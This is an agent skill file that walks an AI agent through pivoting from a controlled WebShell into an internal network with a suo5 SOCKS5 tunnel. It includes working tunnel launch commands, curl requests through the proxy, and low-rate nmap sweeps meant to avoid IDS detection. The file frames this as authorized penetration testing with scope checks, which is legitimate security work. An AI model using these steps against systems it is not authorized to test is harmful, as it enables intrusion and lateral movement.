---
name: suo5-tunnel
description: "Invoke this skill when a target host is already controlled (WebShell or command execution) and you need to pivot into an internal network. Stand up a suo5 SOCKS5 tunnel over the existing HTTP channel, verify which internal hosts are actually reachable, and record the tunnel as boundary-crossing evidence."
---

# suo5-tunnel: pivot into an internal network over an owned HTTP channel

A tunnel is the difference between "a webshell on one box" and "the target's internal network".
suo5 opens a SOCKS5 listener on the operator side and carries every byte through the WebShell
URL, so no inbound port has to be opened on the target.

**Prerequisite:** the worker image must ship the static binary at `/usr/local/bin/suo5`
(pinned version, see `Dockerfile.worker`). If it is missing, record a fact and stop — do not
try to fetch it at runtime; the egress allowlist will block it and the attempt is noisy.

## Hard gates

1. **Scope.** Only internal hosts that are inside the task's authorized scope may be probed
   through the tunnel. A host that is reachable is not automatically in scope — if it is not
   covered, record it as a lead and ask the operator before touching it.
2. **Entry validity.** The WebShell URL must be a shell the operator can reuse (behinder /
   godzilla), not a one-off one-liner. A tunnel over a shell nobody can reconnect to is
   worthless as evidence.
3. **Noise.** Internal scanning through a tunnel is slow by design. Start with a small
   reachability probe (a single TCP connect / `curl -I`), widen only after it answers.
4. **Recording is part of the work.** An unrecorded tunnel does not exist for the report.

## 1. Verify the channel before you tunnel

```bash
# the webshell answers at all
curl -s -o /dev/null -w "%{http_code}\n" "https://target.example.com/upload/x.jsp"

# confirm the shell is still alive (behinder/godzilla client side, or a benign request)
```

A 200 here is not proof of execution — make one harmless check through the same channel
first (e.g. a GET that returns a known token), recorded as a fact.

## 2. Open the tunnel

```bash
# SOCKS5 (default for everything below)
suo5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# HTTP proxy (some tools only speak http)
suo5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http

# shell requires auth
suo5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass
```

Flags: `-t` target shell URL, `-l` local listen, `-m socks5|http`, `--auth user:pass`,
`-r` reconnect interval, `--debug` traffic view.

## 3. Prove the internal network is reachable

Never claim "the tunnel works" because the process is alive — prove it with a real connect
that returns something from the internal host:

```bash
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

A generic reachability sweep over the tunnel:

```bash
# nmap on PATH in the worker is the task-proxy wrapper; for a tunnel use the real binary
# with proxies, or delegate scanning to the intranet-scan skill (fscan/gogo support SOCKS5).
/usr/bin/nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.5 10.0.0.6 \
  --proxies socks4://127.0.0.1:1080 -T2 --max-rate 50 -oN /workspace/internal-probe.txt
```

Keep the rate low (`-T2 --max-rate 50`); an internal IDS is usually the first thing that
notices a foolish scan. Only record hosts that answer.

## 4. Record before you move on

- **Tunnel**: kind `suo5`, listen `127.0.0.1:1080`, entry = the WebShell URL, reach = the
  internal range you actually proved, command = the launch line, bound to the WebShell.
- Then re-check connectivity — a tunnel that is not re-verified is assumed down.
- Each internal host that answered becomes an asset (active, tool = `suo5+nmap`/`suo5+curl`)
  and a fact, before any further testing.
- If the tunnel drops, mark it down and say why; do not leave a "looks alive but does not
  answer" tunnel for the next worker to step through.

## 5. Hand off

The tunnel is the entry point for everything downstream: `intranet-scan` for coverage,
`credential-attack` for reuse, `webshell` for re-establishing the entry if the endpoint dies.
If the tunnel dies mid-task, re-open it before continuing — do not scan manually with a
one-off script.

## Notes

- The tunnel endpoint is a live shell: prefer `-r` and a low profile, do not hammer it.
- Clean up what you opened unless the task explicitly keeps it (the operator decides).
- If the shell URL dies, see the `webshell` skill: re-upload a fresh shell, then re-open the
  tunnel and update the record.
